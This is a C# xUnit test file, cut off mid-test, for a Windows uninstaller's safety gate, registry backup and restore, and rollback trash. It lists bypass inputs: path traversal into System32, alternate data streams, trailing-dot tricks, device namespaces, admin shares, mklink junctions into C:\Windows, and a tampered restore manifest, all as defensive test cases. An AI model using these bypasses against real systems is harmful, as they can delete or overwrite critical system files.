using System.Security.Principal;
using System.Text.Json;
using System.Text.Json.Nodes;
using Microsoft.Win32;
using OpenUninstall.Core;
using UninstallTools;
using Xunit;

namespace OpenUninstall.Tests;

public sealed class CoreEngineTests : IDisposable
{
    private readonly TestEnvironment _environment = new();

    public void Dispose() => _environment.Dispose();

    // 旧的手写快照有意原样验证一次。再显式补齐视图重试，避免只测到缺少 view。
    private static void AddRegistryView(string file, bool addMissingRoot = false)
    {
        var snapshot = JsonNode.Parse(File.ReadAllText(file))!.AsObject();
        snapshot.Add("view", "Registry64");
        if (addMissingRoot)
            snapshot["keys"]!.AsArray().Insert(0, new JsonObject { ["relativePath"] = "", ["values"] = new JsonArray() });
        File.WriteAllText(file, snapshot.ToJsonString());
    }

    private static System.Diagnostics.ProcessStartInfo JunctionCommand(string link, string target) =>
        new(Path.Combine(Environment.SystemDirectory, "cmd.exe"),
            "/d /v:off /c mklink /J \"%OU_TEST_LINK%\" \"%OU_TEST_TARGET%\"")
        {
            UseShellExecute = false,
            CreateNoWindow = true,
            RedirectStandardOutput = true,
            RedirectStandardError = true,
            Environment = { ["OU_TEST_LINK"] = link, ["OU_TEST_TARGET"] = target }
        };

    private static void UnlinkJunctions(params string[] links)
    {
        foreach (var link in links)
            if (Path.Exists(link))
                Directory.Delete(link, recursive: false);
    }

    [Fact]
    public void SafetyGate_BlocksCriticalPathsAndTraversals()
    {
        var sb = SafetyGate.SandboxDir;
        Assert.True(SafetyGate.CheckPath(Path.Combine(sb, "demo", "a.txt"), false).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Windows\System32\kernel32.dll", true).Allowed);
        // 外层测试运行器也可能隔离 TEMP。至少保留原来的八次上跳，并校验实际越界目标。
        var drive = Path.GetPathRoot(sb)!;
        var depth = Path.GetRelativePath(drive, sb).Split('\\').Length;
        var traversal = sb + string.Concat(Enumerable.Repeat(@"\..", Math.Max(8, depth))) + @"\Windows\System32";
        Assert.Equal(Path.Combine(drive, @"Windows\System32"), Path.GetFullPath(traversal));
        Assert.False(SafetyGate.CheckPath(traversal, true).Allowed);
        Assert.False(SafetyGate.CheckPath(sb + @"\..\escaped.txt", false).Allowed);
        Assert.False(SafetyGate.CheckPath("C:/Windows/System32/cmd.exe", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"\\?\C:\Windows\System32\cmd.exe", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files", true).Allowed);
        Assert.False(SafetyGate.CheckPath(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), true).Allowed);
        Assert.False(SafetyGate.CheckPath(sb + "_evil\\a.txt", false).Allowed);
        Assert.True(SafetyGate.CheckPath(@"D:\windows_myapp\data", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"D:\Games\Demo", false).Allowed);
        Assert.True(SafetyGate.CheckPath(@"D:\Games\Demo", true).Allowed);
    }

    [Fact]
    public void SafetyGate_BlocksCriticalRegistryKeysAndContainers()
    {
        Assert.False(SafetyGate.CheckRegistryKey(@"HKEY_LOCAL_MACHINE\SAM\SAM", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SYSTEM\CurrentControlSet", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\Software", true).Allowed);
        Assert.True(SafetyGate.CheckRegistryKey(@"HKCU\Software\OpenUninstall\demo", false).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\Software\OpenUninstall_evil\demo", false).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "", true).Allowed);
        Assert.True(SafetyGate.CheckRegistryValue(@"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "MyApp", true).Allowed);
    }

    [Fact]
    public void RegBackup_LosslessRoundTripAllTypesAndUtf8()
    {
        var key = _environment.RegistryRoot + @"\v2_regbak";

        using (var k = RegBackupService.CreateKey(key)!)
        {
            k.SetValue("StrUtf8", "测试中文-OpenUninstall", RegistryValueKind.String);
            k.SetValue("中文值名", "值内容", RegistryValueKind.String);
            k.SetValue("", "default-val", RegistryValueKind.String);
            k.SetValue("Exp", @"%APPDATA%\OpenUninstall", RegistryValueKind.ExpandString);
            k.SetValue("Multi", new[] { "line1", "中文行2" }, RegistryValueKind.MultiString);
            k.SetValue("HighDword", unchecked((int)0xDEADBEEF), RegistryValueKind.DWord);
            k.SetValue("BigQword", unchecked((long)0x0123456789ABCDEF), RegistryValueKind.QWord);
            k.SetValue("Bin", new byte[] { 0xDE, 0xAD, 0xBE, 0xEF }, RegistryValueKind.Binary);
        }
        using (var sub = RegBackupService.CreateKey(key + @"\子键")!)
            sub.SetValue("SubVal", "world-世界", RegistryValueKind.String);

        var bakFile = Path.Combine(SafetyGate.SandboxDir, "tests", "v2_中文备份.regbak.json");
        try
        {
            var (ok, keys, vals) = RegBackupService.BackupKey(key, bakFile, "UnitTest");
            Assert.True(ok);
            Assert.Equal(2, keys);
            Assert.Equal(9, vals);

            Assert.True(RegBackupService.DeleteKeyTree(key));
            Assert.False(RegBackupService.KeyExists(key));

            var restore = RegBackupService.RestoreBackup(bakFile, apply: true, allowReal: false);
            Assert.True(restore.Ok, restore.Error);

            using var k2 = RegBackupService.OpenKey(key, writable: false)!;
            Assert.Equal("测试中文-OpenUninstall", k2.GetValue("StrUtf8"));
            Assert.Equal("值内容", k2.GetValue("中文值名"));
            Assert.Equal("default-val", k2.GetValue(""));
            Assert.Equal(RegistryValueKind.ExpandString, k2.GetValueKind("Exp"));
            Assert.Equal(new[] { "line1", "中文行2" }, (string[])k2.GetValue("Multi")!);
            Assert.Equal(0xDEADBEEFu, unchecked((uint)(int)k2.GetValue("HighDword")!));
            Assert.Equal(0x0123456789ABCDEFul, unchecked((ulong)(long)k2.GetValue("BigQword")!));
            Assert.Equal(new byte[] { 0xDE, 0xAD, 0xBE, 0xEF }, (byte[])k2.GetValue("Bin")!);

            using var sub2 = RegBackupService.OpenKey(key + @"\子键", writable: false)!;
            Assert.Equal("world-世界", sub2.GetValue("SubVal"));
        }
        finally
        {
            if (File.Exists(bakFile)) File.Delete(bakFile);
        }
    }

    [Fact]
    public void RollbackTrash_MoveAndRestoreDirFileAndRegValue()
    {
        var origTrashEnv = Environment.GetEnvironmentVariable("OU_TRASH_ROOT");
        var testTrash = Path.Combine(SafetyGate.SandboxDir, "v2_test_trash");
        Environment.SetEnvironmentVariable("OU_TRASH_ROOT", testTrash);

        var dir = Path.Combine(SafetyGate.SandboxDir, "v2_rb_dir");
        var nested = Path.Combine(dir, "a", "中文目录");
        var fileInDir = Path.Combine(nested, "data.bin");
        var singleFile = Path.Combine(SafetyGate.SandboxDir, "v2_rb_single.lnk");
        var regKey = _environment.RegistryRoot + @"\v2_rb_reg";

        try
        {
            Directory.CreateDirectory(nested);
            File.WriteAllBytes(fileInDir, new byte[12 * 1024]);
            File.WriteAllText(singleFile, "shortcut-mock");
            using (var rk = RegBackupService.CreateKey(regKey)!)
                rk.SetValue("Entry", "hello", RegistryValueKind.String);

            Assert.InRange(RollbackTrashService.CalcDirectorySizeKb(dir), 12, 16);

            var batchDir = RollbackTrashService.CreateBatchDir("测试批次");
            var mfPath = Path.Combine(batchDir, "manifest.json");
            var mf = new RollbackTrashService.TrashManifest
            {
                Created = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
                TargetName = "测试批次",
                TrashDir = batchDir
            };

            Assert.True(RollbackTrashService.MovePathToTrash(dir, batchDir, 1, out var savedDir, out var isDir));
            Assert.True(isDir);
            Assert.False(Directory.Exists(dir));
            mf.Items.Add(new() { Kind = "dir", OriginalPath = dir, SavedPath = savedDir });

            Assert.True(RollbackTrashService.MovePathToTrash(singleFile, batchDir, 2, out var savedFile, out var isDir2));
            Assert.False(isDir2);
            Assert.False(File.Exists(singleFile));
            mf.Items.Add(new() { Kind = "file", OriginalPath = singleFile, SavedPath = savedFile });

            var regBak = Path.Combine(batchDir, "reg-3.regbak.json");
            Assert.True(RegBackupService.BackupKey(regKey, regBak, "Test").Ok);
            Assert.True(RegBackupService.DeleteKeyTree(regKey));
            Assert.False(RegBackupService.KeyExists(regKey));
            mf.Items.Add(new() { Kind = "regKey", OriginalPath = regKey, SavedPath = regBak });

            RollbackTrashService.SaveManifest(mfPath, mf);

            // Dry-run 校验
            var dry = RollbackTrashService.RestoreBatch(mfPath, apply: false, allowReal: false);
            Assert.True(dry.Ok && dry.DryRun && dry.Restored == 3);
            Assert.False(Directory.Exists(dir));

            // 真实回滚校验
            var res = RollbackTrashService.RestoreBatch(mfPath, apply: true, allowReal: false);
            Assert.True(res.Ok && res.Restored == 3 && res.Failed == 0, res.Error);
            Assert.True(File.Exists(fileInDir));
            Assert.True(File.Exists(singleFile));
            Assert.True(RegBackupService.KeyExists(regKey));
        }
        finally
        {
            Environment.SetEnvironmentVariable("OU_TRASH_ROOT", origTrashEnv);
            RollbackTrashService.RemoveDirectorySafe(dir);
            if (File.Exists(singleFile)) File.Delete(singleFile);
            RollbackTrashService.RemoveDirectorySafe(testTrash);
        }
    }

    [Fact]
    public async Task BcuEngine_EnumeratesInstalledAppsIncludingMultipleSources()
    {
        var engine = new BcuEngineService();
        var apps = await engine.ListAppsAsync(forceRefresh: true);
        Assert.True(apps.Count >= 10, $"Expected >=10 apps, got {apps.Count}");
        Assert.Contains(apps, a => a.UninstallPossible);
    }

    [Fact]
    public void SafetyGate_BlocksExpandedCriticalContainersAndDefenseInDepthRegDelete()
    {
        // 新增受保护目录红线
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files\Common Files", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\ProgramData\Microsoft", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\ProgramData\Package Cache\foo", true).Allowed);
        Assert.False(SafetyGate.CheckPath(Environment.GetFolderPath(Environment.SpecialFolder.MyPictures), true).Allowed);
        Assert.False(SafetyGate.CheckPath(CorePaths.TrashRootDir, true).Allowed);
        Assert.False(SafetyGate.CheckPath(Path.Combine(CorePaths.BackupRootDir, "a.json"), true).Allowed);

        // 新增受保护注册表红线
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\Software\Classes", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Policies\Microsoft", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\Environment", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\exefile", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\Software\OpenUninstall\..\Microsoft", true).Allowed);

        // 纵深防御：底层 DeleteKeyTree 自身拒绝系统关键键
        _environment.WithIsolatedMachineHive(() =>
        {
            Assert.False(RegBackupService.DeleteKeyTree(@"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet", allowReal: true));
            Assert.False(RegBackupService.DeleteKeyTree(@"HKEY_LOCAL_MACHINE\SOFTWARE\Classes", allowReal: true));
        });
    }

    [Fact]
    public void SafetyGate_BlocksNtfsJunctionEscapeToWindows()
    {
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "junction_escape_test");
        var juncPath = Path.Combine(testRoot, "win_link");
        Directory.CreateDirectory(testRoot);
        try
        {
            var psi = JunctionCommand(juncPath, @"C:\Windows");
            using var p = System.Diagnostics.Process.Start(psi)!;
            p.WaitForExit(5000);
            Assert.Equal(0, p.ExitCode);
            Assert.True(SafetyGate.IsReparsePoint(juncPath));

            // 通过沙箱内联接点指向 C:\Windows\System32 必须被永久拒绝（即使 allowReal=true）
            var escapedTarget = Path.Combine(juncPath, "System32", "notepad.exe");
            var vReal = SafetyGate.CheckPath(escapedTarget, allowReal: true);
            Assert.False(vReal.Allowed);
            var vSandbox = SafetyGate.CheckPath(escapedTarget, allowReal: false);
            Assert.False(vSandbox.Allowed);

            // 用系统接口先解绑指向 Windows 的联接点，删除入口只接触夹具内的真实联接点及其目标。
            Directory.Delete(juncPath, recursive: false);
            var outside = Path.Combine(Path.GetTempPath(), "Windows");
            var marker = Path.Combine(Directory.CreateDirectory(Path.Combine(outside, "System32")).FullName, "sentinel");
            File.WriteAllText(marker, "untouched");
            using var link = System.Diagnostics.Process.Start(JunctionCommand(juncPath, outside))!;
            Assert.True(link.WaitForExit(5000));
            Assert.Equal(0, link.ExitCode);
            Assert.True(SafetyGate.IsReparsePoint(juncPath));
            Assert.True(RollbackTrashService.RemoveDirectorySafe(juncPath));
            Assert.False(Directory.Exists(juncPath));
            Assert.True(Directory.Exists(@"C:\Windows\System32"));
            Assert.Equal("untouched", File.ReadAllText(marker));
        }
        finally
        {
            UnlinkJunctions(juncPath);
            Directory.Delete(testRoot, recursive: true);
        }
    }

    [Fact]
    public async Task BcuEngine_NeverAutoChecksJunkForStillInstalledApp()
    {
        var engine = new BcuEngineService();
        var apps = await engine.ListAppsAsync(forceRefresh: true);
        var target = apps.FirstOrDefault(a =>
            a.Source == "Win32" &&
            !string.IsNullOrWhiteSpace(a.InstallLocation) &&
            Directory.Exists(a.InstallLocation) &&
            !string.IsNullOrWhiteSpace(a.RegistryPath));
        Assert.NotNull(target);

        var junk = await engine.ScanJunkByAppIdsAsync(new[] { target!.Id });
        // 目标程序尚未卸载：绝不能默认勾选任何项，也不能将活动安装目录标为 SafetyAllowed=true
        Assert.DoesNotContain(junk, j => j.DefaultChecked);
        var canonInstall = SafetyGate.CanonicalizePath(target.InstallLocation);
        Assert.DoesNotContain(junk, j =>
            j.SafetyAllowed &&
            j.Kind is "dir" or "file" &&
            SafetyGate.PathHasPrefix(SafetyGate.CanonicalizePath(j.Path), canonInstall));
    }

    [Fact]
    public void SafetyGate_BlocksBsodKernelDriversBootFilesAndCoreComMsiRegistry()
    {
        // 防蓝屏/防损坏系统启动与安全组件文件
        Assert.False(SafetyGate.CheckPath(@"D:\SomeApp\myfilter.sys", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files\DriverApp\bus.SYS", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\bootmgr", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\pagefile.sys", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\EFI\Microsoft\Boot\bootmgfw.efi", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files\Windows Defender\MpCmdRun.exe", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files (x86)\Microsoft\EdgeWebView\Application", true).Allowed);

        // 防破坏 MSI 数据库、COM 接口、资源管理器 ShellEx、硬件厂商根键、系统安全注册表
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\Installer\Products\ABCDEF", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCR\Installer\Products\ABCDEF", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\Interface\{11111111-2222-3333-4444-555555555555}", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\.txt\ShellEx\{BB2E617C-0920-11d1-9A0B-00C04FC2D6C1}", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\.pdf\PersistentHandler", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Intel", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\NVIDIA Corporation", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Realtek", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\SharedDLLs", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Microsoft\Cryptography", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Microsoft\Windows Defender", true).Allowed);

        // 允许删除具体子软件键（不误伤正常应用残留）
        Assert.True(SafetyGate.CheckRegistryKey(@"HKCU\Software\MyIndependentApp", true).Allowed);
        Assert.True(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\NVIDIA Corporation\SomeSpecificApp", true).Allowed);
    }

    [Fact]
    public void BcuEngine_ClassifiesDriversSystemComponentsAndRuntimesCorrectly()
    {
        var (l1, _) = BcuEngineService.ClassifyAppRisk(new UninstallTools.ApplicationUninstallerEntry { DisplayName = "Intel(R) Serial IO" });
        var (l2, _) = BcuEngineService.ClassifyAppRisk(new UninstallTools.ApplicationUninstallerEntry { DisplayName = "NVIDIA 图形驱动程序 610.88" });
        var (l3, _) = BcuEngineService.ClassifyAppRisk(new UninstallTools.ApplicationUninstallerEntry { DisplayName = "Realtek Ethernet Controller Driver" });
        var (l4, _) = BcuEngineService.ClassifyAppRisk(new UninstallTools.ApplicationUninstallerEntry { DisplayName = "Microsoft Edge WebView2 Runtime" });
        var (l5, _) = BcuEngineService.ClassifyAppRisk(new UninstallTools.ApplicationUninstallerEntry { DisplayName = "Microsoft Visual C++ 2022 Redistributable (x64)" });
        var (l6, _) = BcuEngineService.ClassifyAppRisk(new UninstallTools.ApplicationUninstallerEntry { DisplayName = "Notepad++" });

        Assert.Equal("critical", l1);
        Assert.Equal("critical", l2);
        Assert.Equal("critical", l3);
        Assert.Equal("critical", l4);
        Assert.Equal("caution", l5);
        Assert.Equal("normal", l6);
    }

    [Fact]
    public void RollbackTrash_BlocksTamperedManifestSavedPathOutsideBatch()
    {
        var batchDir = Path.Combine(SafetyGate.SandboxDir, "tampered_batch_test");
        var mfPath = Path.Combine(batchDir, "manifest.json");
        var destPath = Path.Combine(SafetyGate.SandboxDir, "tampered_out.txt");
        Directory.CreateDirectory(batchDir);
        try
        {
            var mf = new RollbackTrashService.TrashManifest
            {
                Created = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss"),
                TargetName = "TamperTest",
                TrashDir = batchDir,
                Items = new List<RollbackTrashService.ManifestEntry>
                {
                    new() { Kind = "file", OriginalPath = destPath, SavedPath = @"C:\Windows\win.ini" }
                }
            };
            RollbackTrashService.SaveManifest(mfPath, mf);

            // 保留 Windows 路径的预演拒绝，执行模式只提供新建的批次外、沙箱外文件。
            var dry = RollbackTrashService.RestoreBatch(mfPath, apply: false, allowReal: false);
            Assert.False(dry.Ok);
            Assert.Equal(0, dry.Restored);
            Assert.Equal(1, dry.Failed);
            var outside = Path.Combine(Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "Windows")).FullName, "win.ini");
            File.WriteAllText(outside, "untouched");
            mf.Items[0].SavedPath = outside;
            RollbackTrashService.SaveManifest(mfPath, mf);
            var res = RollbackTrashService.RestoreBatch(mfPath, apply: true, allowReal: false);
            Assert.False(res.Ok);
            Assert.Equal(0, res.Restored);
            Assert.Equal(1, res.Failed);
            Assert.False(File.Exists(destPath));
            Assert.Equal("untouched", File.ReadAllText(outside));
        }
        finally
        {
            RollbackTrashService.RemoveDirectorySafe(batchDir);
            if (File.Exists(destPath)) File.Delete(destPath);
        }
    }

    [Fact]
    public void SafetyGate_BlocksDeviceNamespaceUncAdsTrailingDotsAndRelativePaths()
    {
        // 设备命名空间 / NT 命名空间 / Volume GUID / GLOBALROOT / UNC 管理共享
        Assert.False(SafetyGate.CheckPath(@"\\.\C:\Windows\System32\cmd.exe", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"\??\C:\Windows\System32\cmd.exe", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"\\?\Volume{12345678-1234-1234-1234-1234567890ab}\Windows\System32", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"\\?\GLOBALROOT\Device\HarddiskVolume1\Windows\System32", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"\\localhost\C$\Windows\System32", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"\\?\UNC\localhost\C$\Windows\System32", true).Allowed);

        // NTFS 备用数据流 (ADS) 与尾随点号/空格绕过 .sys 与受保护容器
        Assert.False(SafetyGate.CheckPath(@"D:\SomeApp\driver.sys::$DATA", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\bootmgr::$DATA", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"D:\SomeApp\driver.sys.", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"D:\SomeApp\driver.sys ", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Windows.\System32\cmd.exe", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files ", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:\Program Files.", true).Allowed);

        // 相对路径与盘符相对路径
        Assert.False(SafetyGate.CheckPath(@"..\..\Windows\System32", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"relative\folder", true).Allowed);
        Assert.False(SafetyGate.CheckPath(@"C:relative\folder", true).Allowed);

        // 若本机存在 8.3 短名 C:\PROGRA~1，必须展开为 C:\Program Files 并拦截
        if (Directory.Exists(@"C:\PROGRA~1"))
            Assert.False(SafetyGate.CheckPath(@"C:\PROGRA~1", true).Allowed);

        // 合法的盘符长路径前缀在 allowReal=true 时仍应正常放行
        Assert.True(SafetyGate.CheckPath(@"\\?\D:\Games\Demo", true).Allowed);
    }

    [Fact]
    public void SafetyGate_BlocksDirectoryContainingKernelDriverSysOutsideSandbox()
    {
        var tempDir = Path.Combine(Path.GetTempPath(), "ou_redteam_sys_" + Guid.NewGuid().ToString("N")[..8]);
        var driverDir = Path.Combine(tempDir, "drivers");
        var fakeSys = Path.Combine(driverDir, "myfilter.sys");
        var trashDir = Path.Combine(SafetyGate.SandboxDir, "sys_dir_trash_" + Guid.NewGuid().ToString("N")[..8]);
        try
        {
            Directory.CreateDirectory(driverDir);
            Directory.CreateDirectory(trashDir);
            File.WriteAllBytes(fakeSys, new byte[] { 0x4D, 0x5A, 0x90, 0x00 });

            // 含 .sys 内核驱动的真实目录必须被 SafetyGate 与 MovePathToTrash 双重拒绝
            Assert.False(SafetyGate.CheckPath(tempDir, allowReal: true).Allowed);
            Assert.False(RollbackTrashService.MovePathToTrash(tempDir, trashDir, 1, out _, out _, allowReal: true));
            Assert.True(File.Exists(fakeSys));
        }
        finally
        {
            if (File.Exists(fakeSys)) File.Delete(fakeSys);
            if (Directory.Exists(tempDir)) Directory.Delete(tempDir, recursive: true);
            RollbackTrashService.RemoveDirectorySafe(trashDir);
        }
    }

    [Fact]
    public void SafetyGate_BlocksMultiHopNtfsJunctionEscapeToWindows()
    {
        var testRoot = Path.Combine(SafetyGate.SandboxDir, "multihop_junc_" + Guid.NewGuid().ToString("N")[..8]);
        var hop1 = Path.Combine(testRoot, "hop1");
        var realMid = Path.Combine(testRoot, "real_mid");
        var hop2 = Path.Combine(realMid, "hop2");
        Directory.CreateDirectory(realMid);
        try
        {
            void MakeJunction(string link, string target)
            {
                var psi = JunctionCommand(link, target);
                using var p = System.Diagnostics.Process.Start(psi)!;
                p.WaitForExit(5000);
                Assert.Equal(0, p.ExitCode);
            }

            MakeJunction(hop2, @"C:\Windows");
            MakeJunction(hop1, realMid);

            // hop1 -> real_mid, real_mid\hop2 -> C:\Windows
            var escaped = Path.Combine(hop1, "hop2", "System32", "notepad.exe");
            Assert.False(SafetyGate.CheckPath(escaped, allowReal: true).Allowed);
            Assert.False(SafetyGate.CheckPath(escaped, allowReal: false).Allowed);
        }
        finally
        {
            UnlinkJunctions(hop1, hop2);
            Directory.Delete(testRoot, recursive: true);
        }
    }

    [Fact]
    public void SafetyGate_BlocksRegistryDoubleSlashWow6432ClassesAndHkuAliases()
    {
        // 双反斜杠绕过拦截（防 .NET RegistryKey.FixupName 折叠后删掉 HKLM\SYSTEM）
        Assert.False(SafetyGate.CheckRegistryKey(@"HKEY_LOCAL_MACHINE\\SYSTEM\CurrentControlSet", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKEY_LOCAL_MACHINE\SOFTWARE\\Classes\\Interface\{11111111-2222-3333-4444-555555555555}", true).Allowed);
        _environment.WithIsolatedMachineHive(() =>
            Assert.False(RegBackupService.DeleteKeyTree(@"HKEY_LOCAL_MACHINE\\SYSTEM\CurrentControlSet", allowReal: true)));
        Assert.False(SafetyGate.CheckRegistryValue(@"HKEY_LOCAL_MACHINE\\SYSTEM\CurrentControlSet", "TestVal", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryValue(@"HKCU\Software\OpenUninstall\..\Microsoft", "TestVal", true).Allowed);

        // HKLM/HKCU Classes 与 Wow6432Node 完整对齐
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\exefile", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\.exe", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\Directory", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\SOFTWARE\Classes\lnkfile", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Wow6432Node\Classes\.txt\ShellEx\{BB2E617C-0920-11d1-9A0B-00C04FC2D6C1}", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\SOFTWARE\Classes\Wow6432Node\Interface\{11111111-2222-3333-4444-555555555555}", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Classes\.pdf\PersistentHandler\Sub", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\SharedDLLs", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKLM\SOFTWARE\Wow6432Node\Wow6432Node\Microsoft\Windows NT\CurrentVersion", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKCU\SOFTWARE\Classes\VirtualStore\MACHINE\SOFTWARE\NVIDIA Corporation", true).Allowed);

        // HKEY_USERS 系统服务配置树与当前用户 SID 别名、HKEY_CURRENT_CONFIG
        Assert.False(SafetyGate.CheckRegistryKey(@"HKEY_USERS\S-1-5-18\Software\Test", true).Allowed);
        Assert.False(SafetyGate.CheckRegistryKey(@"HKEY_CURRENT_CONFIG\System\CurrentControlSet", true).Allowed);
        var sid = WindowsIdentity.GetCurrent().User?.Value;
        if (!string.IsNullOrEmpty(sid))
        {
            Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{sid}", true).Allowed);
            Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{sid}\Software\Microsoft\Windows NT\CurrentVersion", true).Allowed);
            Assert.False(SafetyGate.CheckRegistryKey($@"HKEY_USERS\{sid}_Classes\exefile", true).Allowed);
        }
    }

    [Fact]
    public void RegBackup_LosslessRoundTripEmptyDefaultRegNoneMaxBitsAndSpecialKeyNames()
    {
        var key = _environment.RegistryRoot + @"\v2_redteam_reg";
        const string specialSub = @"Sub/With:Special*Chars?Name";

        using (var k = RegBackupService.CreateKey(key)!)
        {
            k.SetValue("", "", RegistryValueKind.String); // 空默认值
            k.SetValue("NoneEmpty", Array.Empty<byte>(), RegistryValueKind.None);
            k.SetValue("NoneData", new byte[] { 0x01, 0x02, 0xFF }, RegistryValueKind.None);
            k.SetValue("MaxDword", unchecked((int)0xFFFFFFFF), RegistryValueKind.DWord);
            k.SetValue("MaxQword", unchecked((long)0xFFFFFFFFFFFFFFFF), RegistryValueKind.QWord);
            k.SetValue("RawExpand", @"%WINDIR%\System32", RegistryValueKind.ExpandString);
            k.SetValue("MultiEmpty", new[] { "a", "", "中文" }, RegistryValueKind.MultiString);
        }
        using (var sub = RegBackupService.CreateKey(key + "\\" + specialSub)!)
            sub.SetValue("Key/Val:1", "ok", RegistryValueKind.String);

        var bakFile = Path.Combine(SafetyGate.SandboxDir, "tests", "v2_redteam_reg.regbak.json");
        try
        {
            var (ok, keys, vals) = RegBackupService.BackupKey(key, bakFile);
            Assert.True(ok);
            Assert.Equal(2, keys);
            Assert.Equal(8, vals);

            Assert.True(RegBackupService.DeleteKeyTree(key));
            Assert.False(RegBackupService.KeyExists(key));

            var restore = RegBackupService.RestoreBackup(bakFile, apply: true, allowReal: false);
            Assert.True(restore.Ok, restore.Error);

            using var k2 = RegBackupService.OpenKey(key, writable: false)!;
            Assert.Equal("", k2.GetValue("", null, RegistryValueOptions.DoNotExpandEnvironmentNames));
            Assert.Equal(RegistryValueKind.None, k2.GetValueKind("NoneEmpty"));
            Assert.Empty((byte[])k2.GetValue("NoneEmpty")!);
            Assert.Equal(RegistryValueKind.None, k2.GetValueKind("NoneData"));
            Assert.Equal(new byte[] { 0x01, 0x02, 0xFF }, (byte[])k2.GetValue("NoneData")!);
            Assert.Equal(uint.MaxValue, unchecked((uint)(int)k2.GetValue("MaxDword")!));
            Assert.Equal(ulong.MaxValue, unchecked((ulong)(long)k2.GetValue("MaxQword")!));
            Assert.Equal(@"%WINDIR%\System32", k2.GetValue("RawExpand", null, RegistryValueOptions.DoNotExpandEnvironmentNames));
